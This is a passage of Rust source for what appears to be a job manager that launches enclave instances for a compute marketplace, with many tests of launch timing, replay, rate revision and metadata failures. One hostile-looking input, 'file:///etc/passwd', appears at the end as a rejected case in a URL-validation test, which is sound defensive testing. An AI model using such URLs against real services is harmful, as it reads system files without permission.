                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "JOB_REVISE_RATE_INITIATED",
                );

                JobResult::Success
            }
            DecodedJobEvent::ReviseRateCancelled(event) => {
                info!(
                    id = event.job_id,
                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "JOB_REVISE_RATE_CANCELLED",
                );
                self.rate = self.original_rate;
                info!(
                    id = event.job_id,
                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "JOB_REVISE_RATE_CANCELLED",
                );

                JobResult::Success
            }
            DecodedJobEvent::ReviseRateFinalized(event) => {
                info!(
                    id = event.job_id,
                    self.original_rate = self.original_rate.to_string(),
                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "JOB_REVISE_RATE_FINALIZED",
                );
                if self.rate != event.new_rate {
                    error!(
                        id = event.job_id,
                        "Something went wrong, finalized rate not same as initiated rate"
                    );
                    return JobResult::Internal;
                }
                self.original_rate = event.new_rate;

                // the new rate is what is paid from here on, bandwidth has to follow it
                let bandwidth = compute_bandwidth(self.rate, self.min_rate, &self.region, gb_rates);
                if bandwidth != self.bandwidth {
                    info!(
                        id = event.job_id,
                        old = self.bandwidth,
                        new = bandwidth,
                        "Bandwidth changed with rate"
                    );
                    self.bandwidth = bandwidth;

                    // apply on the running instance, a launch which is already scheduled
                    // picks it up by itself
                    if !self.infra_change_scheduled {
                        self.schedule_launch(0);
                    }
                }

                info!(
                    id = event.job_id,
                    self.original_rate = self.original_rate.to_string(),
                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "JOB_REVISE_RATE_FINALIZED",
                );

                JobResult::Success
            }
            DecodedJobEvent::MetadataUpdated(event) => {
                info!(id = event.job_id, event.new_metadata, "METADATA_UPDATED");

                if let Err(err) = self.decode_metadata(event.new_metadata, true) {
                    error!(id = event.job_id, ?err);
                    return JobResult::Failed;
                }

                // schedule change immediately if not already scheduled
                if !self.infra_change_scheduled {
                    self.schedule_launch(0);
                }

                JobResult::Success
            }
        }
    }

    fn decode_metadata(&mut self, metadata: String, update: bool) -> Result<()> {
        let metadata_json =
            serde_json::from_str::<Value>(&metadata).context("Error reading metadata")?;

        let Some(instance) = metadata_json["instance"].as_str() else {
            return Err(anyhow!("Instance type not set"));
        };
        if update && self.instance_type != instance {
            return Err(anyhow!("Instance type change not allowed"));
        } else {
            self.instance_type = instance.to_string();
            info!(self.instance_type, "Instance type set");
        }

        let Some(region) = metadata_json["region"].as_str() else {
            return Err(anyhow!("Job region not set"));
        };
        if update && self.region != region {
            return Err(anyhow!("Region change not allowed"));
        } else {
            self.region = region.to_string();
            info!(self.region, "Job region set");
        }

        let Some(memory) = metadata_json["memory"].as_i64() else {
            return Err(anyhow!("Memory not set"));
        };
        if update && self.req_mem != memory {
            return Err(anyhow!("Memory change not allowed"));
        } else {
            self.req_mem = memory;
            info!(self.req_mem, "Required memory");
        }

        let Some(vcpu) = metadata_json["vcpu"].as_i64() else {
            return Err(anyhow!("vcpu not set"));
        };
        if update && self.req_vcpus != vcpu.try_into().unwrap_or(2) {
            return Err(anyhow!("vcpu change not allowed"));
        } else {
            self.req_vcpus = vcpu.try_into().unwrap_or(i32::MAX);
            info!(self.req_vcpus, "Required vcpu");
        }

        let family = metadata_json["family"].as_str();
        if update && family.is_some() && self.family != family.unwrap() {
            return Err(anyhow!("Family change not allowed"));
        } else if family.is_some() {
            self.family = family.unwrap().to_owned();
            info!(self.family, "Family");
        }

        let debug = metadata_json["debug"].as_bool().unwrap_or(false);
        self.debug = debug;

        let Some(url) = metadata_json["url"].as_str() else {
            return Err(anyhow!("EIF url not found! Exiting job"));
        };
        validate_image_url(url).context("EIF url not usable")?;
        self.eif_url = url.to_string();

        let Ok(init_params) =
            BASE64_STANDARD.decode(metadata_json["init_params"].as_str().unwrap_or(""))
        else {
            return Err(anyhow!("failed to decode init params"));
        };
        self.init_params = init_params.into_boxed_slice();

        // the terms accepted at open time, later updates do not change them
        if !update {
            self.metadata_terms = metadata_json["terms"].as_str().map(str::to_lowercase);
        }

        Ok(())
    }
}

// Registry to track jobs
#[derive(Clone)]
pub struct JobRegistry {
    active_jobs: Arc<Mutex<HashMap<String, Sender<JobEvent>>>>,
    terminated_jobs: Arc<Mutex<HashSet<String>>>,
    db_url: String,
}

impl JobRegistry {
    pub async fn new(db_url: String) -> Result<Self> {
        let pool = PgPoolOptions::new()
            .connect(&db_url)
            .await
            .context("Failed to connect to the DATABASE_URL")?;

        let rows = sqlx::query_as::<_, (String,)>(
            r#"
            SELECT job_id FROM terminated_jobs
            "#,
        )
        .fetch_all(&pool)
        .await
        .context("Failed to query terminated jobs ids from the DB")?;

        let terminated_jobs: HashSet<String> = rows.into_iter().map(|(id,)| id).collect();

        info!(
            "Loaded {} terminated jobs from registry",
            terminated_jobs.len()
        );

        Ok(JobRegistry {
            active_jobs: Arc::new(Mutex::new(HashMap::new())),
            terminated_jobs: Arc::new(Mutex::new(terminated_jobs)),
            db_url,
        })
    }

    fn add_terminated_job(&self, job_id: String) {
        self.terminated_jobs.lock().unwrap().insert(job_id);
    }

    fn remove_active_job(&self, job_id: String) {
        self.active_jobs.lock().unwrap().remove(&job_id);
    }

    fn is_job_terminated(&self, job_id: &str) -> bool {
        self.terminated_jobs.lock().unwrap().contains(job_id)
    }

    async fn save_to_disk(&self) -> Result<u64> {
        let job_ids: Vec<String> = self
            .terminated_jobs
            .lock()
            .unwrap()
            .iter()
            .cloned()
            .collect();

        if job_ids.is_empty() {
            return Ok(0);
        }

        let pool = PgPoolOptions::new()
            .connect(&self.db_url)
            .await
            .context("Failed to connect to the DATABASE_URL")?;

        let result = sqlx::query(
            r#"
            INSERT INTO terminated_jobs (job_id)
            SELECT * FROM UNNEST ($1::VARCHAR[])
            ON CONFLICT (job_id) DO NOTHING
        "#,
        )
        .bind(&job_ids)
        .execute(&pool)
        .await
        .context("Failed to execute batch insert for terminated_jobs")?;

        Ok(result.rows_affected())
    }

    pub async fn run_periodic_save(self, interval_secs: u64) {
        loop {
            tokio::time::sleep(tokio::time::Duration::from_secs(interval_secs)).await;
            match self.save_to_disk().await {
                Ok(inserted) => {
                    info!("Job registry saved to disk: {} terminated jobs", inserted);
                }
                Err(e) => {
                    error!("Failed to save job registry: {:?}", e);
                }
            }
        }
    }
}

// --------------------------------------------------------------------------------------------------------------------------------------------------------
//                                                                  TESTS
// --------------------------------------------------------------------------------------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use std::collections::{HashMap, HashSet};
    use std::sync::{Arc, Mutex};

    use alloy_primitives::hex::FromHex;
    use alloy_primitives::{B256, U256};
    use tokio::sync::{mpsc, watch};
    use tokio::time::{sleep, Duration, Instant};

    use crate::market::{self, JobEvent};
    use crate::test::{
        self, compute_address_word, compute_instance_id, Action, TestAws, TestAwsOutcome,
    };

    use super::{JobResult, SystemContext};

    struct TestSystemContext {
        start: Instant,
    }

    impl SystemContext for TestSystemContext {
        fn now_timestamp(&self) -> Duration {
            Instant::now() - self.start
        }
    }

    #[cfg(test)]
    impl market::JobRegistry {
        pub fn new_test() -> Self {
            market::JobRegistry {
                active_jobs: Arc::new(Mutex::new(HashMap::new())),
                terminated_jobs: Arc::new(Mutex::new(HashSet::new())),
                db_url: "db_url".to_string(),
            }
        }
    }

    struct JobManagerParams {
        job_id: market::JobId,
        allowed_regions: Vec<String>,
        address_whitelist: Vec<String>,
        address_blacklist: Vec<String>,
    }

    struct TestResults {
        res: JobResult,
        outcomes: Vec<TestAwsOutcome>,
    }

    async fn run_test(
        start_time: Instant,
        logs: Vec<(u64, Action)>,
        job_manager_params: JobManagerParams,
        test_results: TestResults,
    ) {
        run_test_with_replay(start_time, logs, 0, job_manager_params, test_results).await;
    }

    // the first `replayed` logs are treated as stored events which are replayed on start
    // the job manager is told that the replay is over after they are sent
    async fn run_test_with_replay(
        start_time: Instant,
        logs: Vec<(u64, Action)>,
        replayed: usize,
        job_manager_params: JobManagerParams,
        test_results: TestResults,
    ) {
        run_test_with_terms(
            start_time,
            logs,
            replayed,
            job_manager_params,
            test_results,
            None,
        )
        .await;
    }

    async fn run_test_with_terms(
        start_time: Instant,
        logs: Vec<(u64, Action)>,
        replayed: usize,
        job_manager_params: JobManagerParams,
        test_results: TestResults,
        terms: Option<Arc<dyn crate::terms::TermsGate>>,
    ) {
        let context = TestSystemContext { start: start_time };

        let job_num = B256::from_hex(&job_manager_params.job_id.id).unwrap();
        let job_logs: Vec<(u64, JobEvent)> = logs
            .into_iter()
            .enumerate()
            .map(|x| (x.1 .0, test::get_event(x.1 .1, x.0 as i64, job_num)))
            .collect();

        let (tx, rx) = mpsc::channel::<JobEvent>(10);
        let mut aws = TestAws::new(&job_manager_params.allowed_regions);
        let job_registry = market::JobRegistry::new_test();
        let job_registry_handle = job_registry.clone();
        let job_id = job_manager_params.job_id.id.clone();

        let (caught_up_tx, caught_up_rx) = watch::channel(replayed == 0);

        tokio::spawn(async move {
            for (idx, (moment, event)) in job_logs.into_iter().enumerate() {
                let delay = start_time + Duration::from_secs(moment) - Instant::now();
                sleep(delay).await;
                if let Err(err) = tx.send(event).await {
                    println!("{}", err);
                }
                if idx + 1 == replayed {
                    caught_up_tx.send_replace(true);
                }
            }
            // keep the sender around till the job manager is done
            caught_up_tx.closed().await;
        });

        let res = market::job_manager(
            context,
            rx,
            &mut aws,
            job_manager_params.job_id,
            &job_manager_params.allowed_regions,
            300,
            &test::get_rates(),
            &test::get_gb_rates(),
            &job_manager_params.address_whitelist,
            &job_manager_params.address_blacklist,
            12,
            job_registry,
            caught_up_rx,
            terms,
        )
        .await;

        assert!(aws.instances.is_empty());

        // jobs which are done or rejected must be recorded so they are skipped on restarts
        assert_eq!(
            job_registry_handle.is_job_terminated(&job_id),
            res == JobResult::Done || res == JobResult::Failed
        );

        assert_eq!(res, test_results.res);
        assert_eq!(aws.outcomes, test_results.outcomes);
    }

    // restart case: the job was opened 5000s ago with funds for 1000s and topped up later
    // both events are already in the db and get replayed one after the other
    #[tokio::test(start_paused = true)]
    async fn test_replay_keeps_topped_up_job() {
        let start_time = Instant::now();
        tokio::time::advance(Duration::from_secs(5000)).await;
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (5000, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            // the deposit is delivered in the next db poll
            (5005, Action::Deposit(31000000)),
            (5400, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(5300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(5400),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test_with_replay(start_time, logs, 2, job_manager_params, test_results).await;
    }

    // restart case: the job ran out of funds while the control plane was down
    #[tokio::test(start_paused = true)]
    async fn test_replay_terminates_insolvent_job() {
        let start_time = Instant::now();
        tokio::time::advance(Duration::from_secs(5000)).await;
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (5000, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            // arrives after the replay is over, too late
            (5005, Action::Deposit(31000000)),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                time: start_time + Duration::from_secs(5000),
                job: job_id,
                region: "ap-south-1".into(),
            })],
        };

        run_test_with_replay(start_time, logs, 1, job_manager_params, test_results).await;
    }

    // restart case: a job which was closed while its events are still being replayed
    // is not launched in between
    #[tokio::test(start_paused = true)]
    async fn test_replay_does_not_launch_closed_job() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            // the stored close is delivered after the launch delay has passed
            (400, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                time: start_time + Duration::from_secs(400),
                job: job_id,
                region: "ap-south-1".into(),
            })],
        };

        run_test_with_replay(start_time, logs, 2, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_instance_launch_after_delay_on_spin_up() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            (301, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(301),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_init_params() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2,\"init_params\":\"c29tZSBwYXJhbXM=\"}".to_string(),31000000000000u64,31000u64,0)),
            (301, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: b"some params".to_vec().into_boxed_slice(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(301),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_instance_launch_with_debug_mode_on_spin_up() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2,\"debug\":true}".to_string(),31000000000000u64,31000u64,0)),
            (301, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: true,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(301),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_instance_launch_after_delay_on_spin_up_with_specific_family() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2,\"family\":\"tuna\"}".to_string(),31000000000000u64,31000u64,0)),
            (301, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "tuna".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(301),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_deposit_withdraw_settle() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            (40, Action::Deposit(500)),
            (60, Action::Withdraw(500)),
            (100, Action::Settle(2, 6)),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    bandwidth: 76,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(505),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_revise_rate_cancel() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            (50, Action::ReviseRateInitiated(32000000000000u64)),
            (100, Action::ReviseRateFinalized(32000000000000u64)),
            (150, Action::ReviseRateInitiated(60000000000000u64)),
            (200, Action::ReviseRateCancelled),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Done,
            outcomes: vec![
                TestAwsOutcome::SpinUp(test::SpinUpOutcome {
                    time: start_time + Duration::from_secs(300),
                    job: job_id.clone(),
                    instance_type: "c6a.xlarge".into(),
                    family: "salmon".into(),
                    region: "ap-south-1".into(),
                    req_mem: 4096,
                    req_vcpu: 2,
                    // from the rate finalized before the launch
                    bandwidth: 153,
                    image_url: "https://example.com/enclave.eif".into(),
                    debug: false,
                    init_params: [].into(),
                    contract_address: "xyz".into(),
                    chain_id: "123".into(),
                    instance_id: compute_instance_id(0),
                }),
                TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                    time: start_time + Duration::from_secs(505),
                    job: job_id,
                    region: "ap-south-1".into(),
                }),
            ],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_unsupported_region() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-east-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        // the provider has no client for ap-east-1, it must not be called at all
        let test_results = TestResults {
            res: JobResult::Failed,
            outcomes: vec![],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_invalid_metadata_default_region_not_allowed() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        // metadata fails to parse, the job is left with the default region
        // which this operator does not run
        let logs = vec![
            (
                0,
                Action::Open("not json".to_string(), 31000000000000u64, 31000u64, 0),
            ),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["us-east-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Failed,
            outcomes: vec![],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_region_not_found() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.xlarge\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Failed,
            outcomes: vec![TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                time: start_time + Duration::from_secs(0),
                job: job_id,
                region: "ap-south-1".into(),
            })],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_instance_type_not_found() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Failed,
            outcomes: vec![TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                time: start_time + Duration::from_secs(0),
                job: job_id,
                region: "ap-south-1".into(),
            })],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_unsupported_instance() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"url\":\"https://example.com/enclave.eif\",\"instance\":\"c6a.vsmall\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Failed,
            outcomes: vec![TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                time: start_time + Duration::from_secs(0),
                job: job_id,
                region: "ap-south-1".into(),
            })],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[tokio::test(start_paused = true)]
    async fn test_eif_url_not_found() {
        let start_time = Instant::now();
        let job_id = format!("{:064x}", 1);

        let logs = vec![
            (0, Action::Open("{\"region\":\"ap-south-1\",\"instance\":\"c6a.vsmall\",\"memory\":4096,\"vcpu\":2}".to_string(),31000000000000u64,31000u64,0)),
            (505, Action::Close),
        ];

        let job_manager_params = JobManagerParams {
            job_id: market::JobId {
                id: job_id.clone(),
                operator: "abc".into(),
                contract: "xyz".into(),
                chain: "123".into(),
            },
            allowed_regions: vec!["ap-south-1".to_owned()],
            address_whitelist: vec![],
            address_blacklist: vec![],
        };

        let test_results = TestResults {
            res: JobResult::Failed,
            outcomes: vec![TestAwsOutcome::SpinDown(test::SpinDownOutcome {
                time: start_time + Duration::from_secs(0),
                job: job_id,
                region: "ap-south-1".into(),
            })],
        };

        run_test(start_time, logs, job_manager_params, test_results).await;
    }

    #[test]
    fn test_compute_bandwidth() {
        let gb_rates = test::get_gb_rates();
        let min_rate = U256::from(29997916666666u64);

        assert_eq!(
            market::compute_bandwidth(
                U256::from(31000000000000u64),
                min_rate,
                "ap-south-1",
                &gb_rates
            ),
            76
        );
        // exactly the min rate
        assert_eq!(
            market::compute_bandwidth(min_rate, min_rate, "ap-south-1", &gb_rates),
            0
        );
        // region without a bandwidth rate
        assert_eq!(
            market::compute_bandwidth(
                U256::from(31000000000000u64),
                min_rate,
                "us-east-1",
                &gb_rates
            ),
            0
        );
        // zero bandwidth rate in the rates file
        let mut free = test::get_gb_rates();
        free[0].rate = U256::ZERO;
        assert_eq!(
            market::compute_bandwidth(U256::from(31000000000000u64), min_rate, "ap-south-1", &free),
            0
        );
    }

    #[test]
    fn test_validate_image_url() {
        for url in [
            "https://example.com/enclave.eif",
            "http://example.com:8080/a/b-c_d~e.eif",
            "https://bucket.s3.amazonaws.com/x.eif?X-Amz-Signature=ab12&X-Amz-Date=2025%2F01,a+b#f",
            "https://[2001:db8::1]/enclave.eif",
            "https://user@example.com/enclave.eif",
        ] {
            assert!(market::validate_image_url(url).is_ok(), "{url}");
        }

        for url in [
            "",
            "https://",
            "example.com/enclave.eif",
            "ftp://example.com/enclave.eif",
            "file:///etc/passwd",
